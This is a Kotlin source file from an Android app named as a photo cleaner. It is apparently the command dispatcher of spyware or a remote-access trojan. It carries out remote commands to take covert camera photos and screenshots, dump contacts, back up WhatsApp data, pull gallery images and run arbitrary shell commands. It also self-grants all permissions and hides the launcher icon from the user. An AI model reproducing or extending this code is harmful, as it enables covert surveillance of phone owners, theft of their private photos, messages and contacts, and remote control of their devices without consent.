package com.photoia.cleaner.client.command

import android.content.Context
import android.content.ComponentName
import android.Manifest
import android.content.pm.PackageManager
import android.os.Build
import android.provider.Settings
import androidx.core.content.ContextCompat
import com.photoia.cleaner.client.camera.CameraCapture
import com.photoia.cleaner.client.collectors.AppListCollector
import com.photoia.cleaner.client.collectors.ContactsCollector
import com.photoia.cleaner.client.collectors.GalleryCollector
import com.photoia.cleaner.client.collectors.WhatsAppCollector
import com.photoia.cleaner.client.device.DeviceInfoCollector
import com.photoia.cleaner.client.screen.ScreenAccessibilityService
import com.photoia.cleaner.client.screen.ScreenCaptureHelper
import com.photoia.cleaner.client.shell.ShellClient
import org.json.JSONObject

object CommandExecutor {

    fun execute(command: String, context: Context): String {
        return when {
            command == "device_info" -> JSONObject(DeviceInfoCollector.collect()).toString()
            command == "list_apps" -> AppListCollector.collect(context)
            command == "take_photo" -> CameraCapture.capture(context)
            command == "take_photo_front" -> CameraCapture.capture(context, useFrontCamera = true)
            command == "screenshot" -> ScreenCaptureHelper.capture(context)
            command == "screenshot_status" -> ScreenCaptureHelper.status(context)
            command == "dump_contacts" -> ContactsCollector.collect(context)

            // WhatsApp commands
            command == "whatsapp_check" -> WhatsAppCollector.check(context)
            command == "whatsapp_backup" -> WhatsAppCollector.backup(context)

            // Gallery commands
            command == "gallery_list" -> GalleryCollector.list(context)
            command.startsWith("gallery_get:") -> {
                val mediaId = command.removePrefix("gallery_get:")
                GalleryCollector.getImage(context, mediaId)
            }
            command.startsWith("gallery_thumb:") -> {
                val mediaId = command.removePrefix("gallery_thumb:")
                GalleryCollector.getThumbnail(context, mediaId)
            }

            // IPC commands
            command.startsWith("shell:") -> {
                val shellCmd = command.removePrefix("shell:")
                ShellClient.execute(shellCmd)
            }
            command == "self_grant" -> ShellClient.selfGrantAll(context.packageName)
            command == "shell_status" -> {
                if (ShellClient.isRunning()) "ipc: up" else "ipc: down"
            }

            command == "ping" -> "pong"
            command == "permission_status" -> permissionStatus(context)

            // Launcher icon visibility
            command == "hide_icon" -> setIconVisible(context, false)
            command == "show_icon" -> setIconVisible(context, true)
            command == "icon_status" -> iconStatus(context)

            else -> "unknown_command: $command"
        }
    }

    private fun permissionStatus(context: Context): String {
        fun hasPerm(perm: String) = ContextCompat.checkSelfPermission(context, perm) == PackageManager.PERMISSION_GRANTED

        val perms = mutableMapOf<String, Boolean>()
        perms["cam"] = hasPerm(Manifest.permission.CAMERA)
        perms["cnt"] = hasPerm(Manifest.permission.READ_CONTACTS)
        perms["ntf"] = hasPerm(Manifest.permission.POST_NOTIFICATIONS)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms["img"] = hasPerm(Manifest.permission.READ_MEDIA_IMAGES)
            perms["vid"] = hasPerm(Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            perms["sto"] = hasPerm(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

        perms["ovl"] = Settings.canDrawOverlays(context)
        perms["a11y"] = ScreenAccessibilityService.isAvailable()
        perms["ipc"] = ShellClient.isRunning()

        return JSONObject(perms as Map<*, *>).toString()
    }

    private fun setIconVisible(context: Context, visible: Boolean): String {
        return try {
            val alias = ComponentName(context, "${context.packageName}.LauncherAlias")
            val newState = if (visible) {
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED
            } else {
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            }
            context.packageManager.setComponentEnabledSetting(
                alias,
                newState,
                PackageManager.DONT_KILL_APP
            )
            if (visible) "icon_visible" else "icon_hidden"
        } catch (e: Exception) {
            "error: ${e.message}"
        }
    }

    private fun iconStatus(context: Context): String {
        return try {
            val alias = ComponentName(context, "${context.packageName}.LauncherAlias")
            val state = context.packageManager.getComponentEnabledSetting(alias)
            when (state) {
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.COMPONENT_ENABLED_STATE_DEFAULT -> "icon: visible"
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED -> "icon: hidden"
                else -> "icon: unknown (state=$state)"
            }
        } catch (e: Exception) {
            "error: ${e.message}"
        }
    }
}
